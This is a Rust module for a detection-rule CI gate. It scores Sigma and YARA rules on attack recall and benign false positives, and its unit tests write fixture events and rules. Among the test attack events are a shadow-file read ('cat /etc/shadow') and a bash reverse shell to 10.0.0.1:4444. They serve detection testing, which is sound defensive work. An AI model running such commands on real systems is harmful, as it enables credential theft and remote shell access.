//! CI/CD regression gate enforcing attack recall and benign false-positive thresholds.

use crate::cli::GateArgs;
use crate::engine::normalizer::load_events_from_jsonl;
use crate::engine::sigma::load_sigma_rules;
use crate::engine::yara::YaraEngine;
use crate::error::SigCiError;
use crate::report::json::write_json_report;
use crate::report::markdown::{format_summary_table, write_markdown_report};
use crate::runner::diff::is_attack_event_detected;
use crate::runner::replay::collect_artifact_files;
use anyhow::Result;
use colored::Colorize;
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;

/// Evaluation results from a CI regression gate check.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct GateSummary {
    pub attack_total: usize,
    pub attack_detected: usize,
    pub attack_recall_pct: f64,
    pub benign_total: usize,
    pub benign_fp: usize,
    pub benign_fp_pct: f64,
    pub artifacts_total: usize,
    pub artifacts_detected: usize,
    pub benign_artifacts_total: usize,
    pub benign_artifacts_fp: usize,
    pub missed_attack_events: Vec<String>,
    pub missed_artifacts: Vec<String>,
    pub false_positives_by_rule: BTreeMap<String, Vec<String>>,
    pub false_positive_artifacts: Vec<String>,
    pub passed: bool,
}

/// Evaluates rules against attack and benign datasets and enforces `--min-recall` and `--max-fp`.
pub fn execute_gate(args: &GateArgs) -> Result<GateSummary, SigCiError> {
    let sigma_rules = load_sigma_rules(&args.rules)?;
    let attack_events = load_events_from_jsonl(&args.attack)?;
    let benign_events = load_events_from_jsonl(&args.benign)?;

    let mut sigma_attack_detected = 0usize;
    let mut missed_attack_events = Vec::new();
    for (idx, evt) in attack_events.iter().enumerate() {
        if is_attack_event_detected(evt, &sigma_rules) {
            sigma_attack_detected += 1;
        } else {
            let label = if evt.id.is_empty() {
                format!("line-{}", idx + 1)
            } else {
                evt.id.clone()
            };
            missed_attack_events.push(label);
        }
    }

    let yara_engine = if args.artifacts.is_some() || args.benign_artifacts.is_some() {
        Some(YaraEngine::from_path(&args.rules)?)
    } else {
        None
    };

    let mut missed_artifacts = Vec::new();
    let (artifacts_total, artifacts_detected) = if let Some(artifacts_path) = &args.artifacts {
        let engine = yara_engine.as_ref().expect("YARA engine loaded");
        let files = collect_artifact_files(artifacts_path)?;
        let mut detected = 0;
        for file_path in &files {
            if !engine.scan_file(file_path)?.is_empty() {
                detected += 1;
            } else {
                let name = file_path
                    .file_name()
                    .and_then(|n| n.to_str())
                    .unwrap_or("<artifact>")
                    .to_string();
                missed_artifacts.push(name);
            }
        }
        (files.len(), detected)
    } else {
        (0, 0)
    };

    let mut false_positives_by_rule: BTreeMap<String, Vec<String>> = BTreeMap::new();
    let mut sigma_benign_fp = 0usize;
    for (idx, evt) in benign_events.iter().enumerate() {
        let mut evt_matched = false;
        let label = if evt.id.is_empty() {
            format!("line-{}", idx + 1)
        } else {
            evt.id.clone()
        };
        for rule in &sigma_rules {
            if rule.matches(evt) {
                evt_matched = true;
                false_positives_by_rule
                    .entry(rule.id.clone())
                    .or_default()
                    .push(label.clone());
            }
        }
        if evt_matched {
            sigma_benign_fp += 1;
        }
    }

    let mut false_positive_artifacts = Vec::new();
    let (benign_artifacts_total, benign_artifacts_fp) =
        if let Some(benign_artifacts_path) = &args.benign_artifacts {
            let engine = yara_engine.as_ref().expect("YARA engine loaded");
            let files = collect_artifact_files(benign_artifacts_path)?;
            let mut fp_count = 0usize;
            for file_path in &files {
                let matches = engine.scan_file(file_path)?;
                if !matches.is_empty() {
                    fp_count += 1;
                    let name = file_path
                        .file_name()
                        .and_then(|n| n.to_str())
                        .unwrap_or("<benign_artifact>")
                        .to_string();
                    false_positive_artifacts.push(name.clone());
                    for rule_name in matches {
                        false_positives_by_rule
                            .entry(rule_name)
                            .or_default()
                            .push(name.clone());
                    }
                }
            }
            (files.len(), fp_count)
        } else {
            (0, 0)
        };

    let attack_total = attack_events.len() + artifacts_total;
    let attack_detected = sigma_attack_detected + artifacts_detected;
    let attack_recall_pct = if attack_total == 0 {
        100.0
    } else {
        (attack_detected as f64 / attack_total as f64) * 100.0
    };

    let benign_total = benign_events.len() + benign_artifacts_total;
    let benign_fp = sigma_benign_fp + benign_artifacts_fp;
    let benign_fp_pct = if benign_total == 0 {
        0.0
    } else {
        (benign_fp as f64 / benign_total as f64) * 100.0
    };

    let passed = attack_recall_pct >= args.min_recall && benign_fp_pct <= args.max_fp;

    let summary = GateSummary {
        attack_total,
        attack_detected,
        attack_recall_pct,
        benign_total,
        benign_fp,
        benign_fp_pct,
        artifacts_total,
        artifacts_detected,
        benign_artifacts_total,
        benign_artifacts_fp,
        missed_attack_events,
        missed_artifacts,
        false_positives_by_rule,
        false_positive_artifacts,
        passed,
    };

    if let Some(md_out) = &args.markdown_out {
        let (headers, rows) = build_gate_table(&summary, args);
        write_markdown_report(md_out, "Detection Regression Gate", &headers, &rows)?;
    }

    if let Some(json_out) = &args.json_out {
        write_json_report(json_out, &summary)?;
    }

    if !passed {
        return Err(SigCiError::GateFailed(format!(
            "recall {:.2}% (required >= {:.2}%), false-positive rate {:.2}% (required <= {:.2}%)",
            attack_recall_pct, args.min_recall, benign_fp_pct, args.max_fp
        )));
    }

    Ok(summary)
}

fn build_gate_table(
    summary: &GateSummary,
    args: &GateArgs,
) -> ([&'static str; 4], Vec<Vec<String>>) {
    let headers = ["Check", "Measured", "Threshold", "Status"];
    let recall_ok = summary.attack_recall_pct >= args.min_recall;
    let fp_ok = summary.benign_fp_pct <= args.max_fp;

    let rows = vec![
        vec![
            "Attack Recall".to_string(),
            format!(
                "{}/{} ({:.2}%)",
                summary.attack_detected, summary.attack_total, summary.attack_recall_pct
            ),
            format!(">= {:.2}%", args.min_recall),
            if recall_ok { "PASS" } else { "FAIL" }.to_string(),
        ],
        vec![
            "Benign False Positives".to_string(),
            format!(
                "{}/{} ({:.2}%)",
                summary.benign_fp, summary.benign_total, summary.benign_fp_pct
            ),
            format!("<= {:.2}%", args.max_fp),
            if fp_ok { "PASS" } else { "FAIL" }.to_string(),
        ],
    ];
    (headers, rows)
}

/// Executes the `gate` subcommand and fails with non-zero exit if thresholds are violated.
pub fn run(args: &GateArgs) -> Result<()> {
    let summary = execute_gate(args)?;
    let (headers, rows) = build_gate_table(&summary, args);
    println!(
        "{} CI Regression Gate Passed\n{}",
        "[GATE PASS]".green().bold(),
        format_summary_table(&headers, &rows)
    );
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    fn temp_test_dir(name: &str) -> PathBuf {
        let mut dir = std::env::temp_dir();
        dir.push(format!("sig_ci_gate_{name}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn test_gate_passes_when_recall_and_fp_within_thresholds() {
        let dir = temp_test_dir("pass");
        let rules_dir = dir.join("rules");
        fs::create_dir_all(&rules_dir).unwrap();

        fs::write(
            rules_dir.join("shadow.yml"),
            r#"
title: Shadow Access
id: 99999999-0000-0000-0000-000000000001
tags:
  - attack.t1003.008
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: '/etc/shadow'
  filter_pam:
    Image|endswith: '/unix_chkpwd'
  condition: sel and not filter_pam
"#,
        )
        .unwrap();

        let attack_path = dir.join("attack.jsonl");
        fs::write(
            &attack_path,
            r#"{"id":"a1","category":"process_creation","expected_rule":"99999999-0000-0000-0000-000000000001","Image":"/usr/bin/cat","CommandLine":"cat /etc/shadow"}"#,
        )
        .unwrap();

        let benign_path = dir.join("benign.jsonl");
        fs::write(
            &benign_path,
            r#"{"id":"b1","category":"process_creation","Image":"/sbin/unix_chkpwd","CommandLine":"/sbin/unix_chkpwd root nullok"}"#,
        )
        .unwrap();

        let args = GateArgs {
            rules: rules_dir,
            attack: attack_path,
            benign: benign_path,
            artifacts: None,
            benign_artifacts: None,
            min_recall: 100.0,
            max_fp: 0.0,
            markdown_out: None,
            json_out: None,
        };

        let summary = execute_gate(&args).expect("gate should pass");
        let _ = fs::remove_dir_all(&dir);

        assert!(summary.passed);
        assert_eq!(summary.attack_detected, 1);
        assert_eq!(summary.benign_fp, 0);
    }

    #[test]
    fn test_gate_fails_when_false_positives_exceed_threshold() {
        let dir = temp_test_dir("fail_fp");
        let rules_dir = dir.join("rules");
        fs::create_dir_all(&rules_dir).unwrap();

        fs::write(
            rules_dir.join("noisy.yml"),
            r#"
title: Noisy Rule
id: 99999999-0000-0000-0000-000000000002
tags:
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    Image|endswith: '/bash'
  condition: sel
"#,
        )
        .unwrap();

        let attack_path = dir.join("attack.jsonl");
        fs::write(
            &attack_path,
            r#"{"id":"a1","category":"process_creation","Image":"/bin/bash","CommandLine":"bash -i"}"#,
        )
        .unwrap();

        let benign_path = dir.join("benign.jsonl");
        fs::write(
            &benign_path,
            r#"{"id":"b1","category":"process_creation","Image":"/bin/bash","CommandLine":"bash /etc/cron.daily/logrotate"}"#,
        )
        .unwrap();

        let args = GateArgs {
            rules: rules_dir,
            attack: attack_path,
            benign: benign_path,
            artifacts: None,
            benign_artifacts: None,
            min_recall: 100.0,
            max_fp: 0.0,
            markdown_out: None,
            json_out: None,
        };

        let err = execute_gate(&args).expect_err("gate should fail on benign FP");
        let _ = fs::remove_dir_all(&dir);
        assert!(matches!(err, SigCiError::GateFailed(_)));
    }

    #[test]
    fn test_gate_fails_on_low_recall_and_still_writes_markdown_summary() {
        let dir = temp_test_dir("fail_recall");
        let rules_dir = dir.join("rules");
        let artifacts_dir = dir.join("artifacts");
        fs::create_dir_all(&rules_dir).unwrap();
        fs::create_dir_all(&artifacts_dir).unwrap();

        fs::write(
            rules_dir.join("strict.yml"),
            r#"
title: Strict Rule
id: 99999999-0000-0000-0000-000000000003
tags:
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: 'nonexistent_payload_xyz'
  condition: sel
"#,
        )
        .unwrap();

        fs::write(
            rules_dir.join("elf.yar"),
            r#"
rule ElfMarker {
    strings:
        $a = "ELF_MARKER_TEST"
    condition:
        $a
}
"#,
        )
        .unwrap();

        fs::write(artifacts_dir.join("sample.bin"), b"ELF_MARKER_TEST").unwrap();

        let attack_path = dir.join("attack.jsonl");
        fs::write(
            &attack_path,
            r#"{"id":"a1","category":"process_creation","CommandLine":"bash -i >& /dev/tcp/10.0.0.1/4444"}"#,
        )
        .unwrap();

        let benign_path = dir.join("benign.jsonl");
        fs::write(
            &benign_path,
            r#"{"id":"b1","category":"process_creation","CommandLine":"uptime"}"#,
        )
        .unwrap();

        let md_path = dir.join("gate_fail.md");
        let args = GateArgs {
            rules: rules_dir,
            attack: attack_path,
            benign: benign_path,
            artifacts: Some(artifacts_dir),
            benign_artifacts: None,
            min_recall: 100.0,
            max_fp: 0.0,
            markdown_out: Some(md_path.clone()),
            json_out: None,
        };

        let err = execute_gate(&args).expect_err("gate should fail when recall is 50%");
        assert!(
            md_path.exists(),
            "markdown report must be written even on gate failure"
        );
        let md_text = fs::read_to_string(&md_path).unwrap();
        let _ = fs::remove_dir_all(&dir);

        assert!(matches!(err, SigCiError::GateFailed(_)));
        assert!(md_text.contains("1/2 (50.00%)"));
        assert!(md_text.contains("FAIL"));
    }
}
